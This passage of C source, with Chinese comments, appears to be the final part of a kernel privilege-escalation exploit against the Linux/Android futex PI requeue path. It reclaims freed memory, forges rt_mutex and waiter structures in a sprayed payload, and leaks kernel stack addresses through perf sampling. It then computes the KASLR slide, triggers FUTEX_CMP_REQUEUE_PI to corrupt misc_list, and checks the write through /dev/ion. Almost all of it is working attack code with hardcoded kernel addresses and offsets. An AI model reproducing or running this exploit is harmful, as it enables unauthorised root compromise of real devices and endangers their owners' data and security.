      printf("RECLAIM_SENT=%d partial=%d min=%ld max=%ld (NSOCK=%d x NSEND=%d, want=%zu)\n", sent_tot, partial, (long)min_sent, (long)max_sent, NSOCK, NSEND, sizeof skb); fflush(stdout);
      printf("AFTER_RECLAIM MemFree=%ld Slab=%ld\n", memfree_kb(), meminfo_kb("Slab")); fflush(stdout);
      printf("RECLAIM done lock=0x%llx w0=0x%llx\\n",
             (unsigned long long)fake_lock, (unsigned long long)fake_w0); fflush(stdout);
      printf("base=0x%llx lock=0x%llx\\n",
             (unsigned long long)base, (unsigned long long)fake_lock); fflush(stdout);
      goto have_page;
    }
    return 1;
  }
have_page:;
  /* ★ 直接基于 KernelSnitch 给出的 mm_struct 地址：
   *   mm+0x00 mmap=0, mm+0x08 mm_rb=0
   *   mm+0x70 = 0                 → fake_lock+0x00 = wait_lock = 0 ✓
   *   mm+0x78 = &mmlist           → fake_lock+0x08 = rb_root ✓
   *   mm+0x80 = &mmlist           → fake_lock+0x10 = rb_leftmost = 合法指针 ✓
   *   mm+0x88 = 0                 → fake_lock+0x18 = owner = 0 ✓
   */
  /* 已在上面的 reclaim 段设置 fake_lock/fake_w0（参考顺序） */
  printf("base=0x%llx lock=0x%llx w0=0x%llx\n",
    (unsigned long long)base,(unsigned long long)fake_lock,(unsigned long long)fake_w0); fflush(stdout);
  /* payload：LOCK 段 + W0 段 */
  static char buf[SKB_SEND];
  for (int off=0; off+W0_OFF+0x80 < SKB_SEND; off+=32768){
    unsigned char *p=(unsigned char*)buf+off;
    *(uint64_t*)(p+LOCK_OFF+0x00)=0;          /* wait_lock */
    *(uint64_t*)(p+LOCK_OFF+0x08)=fake_w0;    /* waiters.rb_node */
    *(uint64_t*)(p+LOCK_OFF+0x10)=fake_w0;    /* rb_leftmost */
    *(uint64_t*)(p+LOCK_OFF+0x18)=0;          /* owner=NULL */
    /* ★ 坑3: 伪造 waiter (w0) 的 prio 写 1000（超级不优），
     *   保证我们的 W(prio=120) 永远是 top waiter → 触发 [11] 分支 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* w0.__rb_parent_color = 1 (black, no parent) */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x30)=0;            /* w0.task = NULL */
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* w0.lock = fake_lock */
    *(uint64_t*)(p+W0_OFF+0x40)=1000;         /* ★★ w0.prio = 1000 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* fake_waiter 黑节点 */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* fake_waiter->lock */
  }
  /* ★ 旧的 2000 次 DGRAM 喷溅已删除：它会在正确的 reclaim 之后
   *   用旧 buf 的内容重新覆盖我们刚回收的页。 */
  printf("sprayed=0 (old spray disabled, using reference reclaim)\n"); fflush(stdout);
  /* EDEADLK */
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;
  pthread_t tw,to;
  /* ★ 启动 scratch 线程（提供 dummy），由 main 测量其栈底 */
  {
    pthread_t ts;
    pthread_create(&ts, NULL, scratch_min, NULL);
    { int w=0; while(!g_scm.ready && w<5000){ usleep(1000); w++; } }
    int tid = g_scm.tid;
    uint64_t base = 0;
    for (int attempt = 0; attempt < 4 && base == 0; attempt++) {
      if (perf_setup(tid) != 0) { usleep(5000); continue; }
      g_scm.cmd = 1;
      { int w2=0; while (g_scm.cmd != 3 && w2 < 500) { usleep(1000); w2++; } }
      usleep(10000);
      uint64_t b = perf_stack_base(tid);
      perf_close();
      if (b >= 0xffffff8010000000ULL && b < 0xffffffc000000000ULL) base = b;
    }
    g_dwin = base + 0x3CB0;
    printf("SCRATCH_MIN tid=%d base=%#llx win=%#llx\n", tid,
           (unsigned long long)base, (unsigned long long)g_dwin); fflush(stdout);
    g_scm.cmd = 2;
  }
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  /* ★ 必须等 owner_thread 真正阻塞在 f_chain 上，否则 requeue 成不了环 */
  { int k; char wcbuf[128];
    for (k = 0; k < 3000; k++) {
      char pp[128]; wcbuf[0] = 0;
      snprintf(pp, sizeof pp, "/proc/self/task/%d/wchan", owner_tid);
      FILE *f = fopen(pp, "r");
      if (f) { if (fgets(wcbuf, sizeof wcbuf, f)) { char *nl=strchr(wcbuf,'\n'); if(nl)*nl=0; } fclose(f); }
      if (wcbuf[0] && strcmp(wcbuf, "0") != 0) break;
      usleep(1000);
    }
    printf("OWNER_WCHAN=%s (waited %d ms)\n", wcbuf, k);
    fflush(stdout);
    usleep(50000);   /* ★ 让 A 稳定停在 f_chain 的 rt_mutex 等待上 */
  }
  { int w = 0; while (!waiter_sampled && w < 20000) { usleep(1000); w++; } }
  {   /* ★ perf 采样得到 stack_base → W = stack_base + 0x3CE0 */
      uint64_t sb = perf_stack_base(waiter_tid);
      if (sb) {
        g_W = sb + 0x3CE0ULL;
        printf("PERF stack_base=%#llx  W=%#llx\n",
               (unsigned long long)sb, (unsigned long long)g_W);
        { uint64_t sl = perf_compute_slide();
          /* ★ 最小实验：写 *(misc_list.next) = g_dwin（一个有效指针） */
          g_sel   = 0xffffff800a57a558ULL + sl;   /* &misc_list.head.next */
          g_child = g_dwin;                        /* 写出的值 = scratch 窗口 */
          printf("MINEXP misc_list=%#llx R=%#llx\n",
                 (unsigned long long)g_sel, (unsigned long long)g_child); fflush(stdout);
          g_minor = 255;
          printf("PERF misc_list=%#llx minor=%u\n",
                 (unsigned long long)g_sel, g_minor);
          fflush(stdout);
        }
      } else {
        printf("PERF failed to sample waiter_tid=%d -- aborting (g_W=0)\n", waiter_tid);
        fflush(stdout);
        return 1;          /* ★ g_W==0 时绝不能触发链：word13 会写成 -0x30 */
      }
      fflush(stdout);
  }
  usleep(100000);
  {   /* ★ 验证每个线程的 wchan（阻塞在哪个内核函数） */
      DIR *d = opendir("/proc/self/task");
      struct dirent *de;
      int shown = 0;
      while (d && (de = readdir(d)) && shown < 8) {
        if (de->d_name[0] == '.') continue;
        char pg[128]; char wc[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/wchan", de->d_name);
        FILE *wf = fopen(pg, "r");
        if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
        char st[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/stat", de->d_name);
        FILE *sf = fopen(pg, "r");
        if (sf) { if (fgets(st, sizeof st, sf)) { char *p2 = strrchr(st, ')'); if (p2 && p2[1]==' ') memmove(st, p2+2, strlen(p2+2)+1); } fclose(sf); }
        printf("TID %s state=[%.2s] wchan=%s\n", de->d_name, st, wc); fflush(stdout);
        shown++;
      }
      if (d) closedir(d);
  }
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done_edeadlk=1;
  { int w=0; while(!armed && w<8000){ usleep(1000); w++; } }
  usleep(200000);   /* 给 pselect 200ms 进入内核并完成拷贝 */
  printf("forged=%d armed=%d\n",forged,armed); fflush(stdout);
  {   /* ★ 验证 waiter 线程现在阻塞在 pselect6（进内核了） */
      char pg[128]; char wc[128] = "-";
      snprintf(pg, sizeof pg, "/proc/self/task/%d/wchan", waiter_tid);
      FILE *wf = fopen(pg, "r");
      if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
      printf("WAITER_WCHAN=%s\n", wc); fflush(stdout);
  }
  usleep(300000);
  struct sched_attr_k at;
  for(int i=0;i<8;i++){
    memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
    at.sched_nice=(i%2)?-5:5; errno=0;
    long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
    printf("sched_setattr[%d] ret=%ld errno=%d\n",i,sr,errno); fflush(stdout);
  }
  { /* ★ 验证写入：misc_list.next 若被改成 g_dwin ⇒ /dev/ion 的 minor 127 找不到 ⇒ ENODEV */
    errno = 0;
    int ifd = open("/dev/ion", O_RDWR);
    printf("ION fd=%d errno=%d\n", ifd, errno); fflush(stdout);
    if (ifd >= 0) close(ifd);
  }
  printf("SURVIVED\n"); fflush(stdout);
  sleep(2);
  return 0;
}
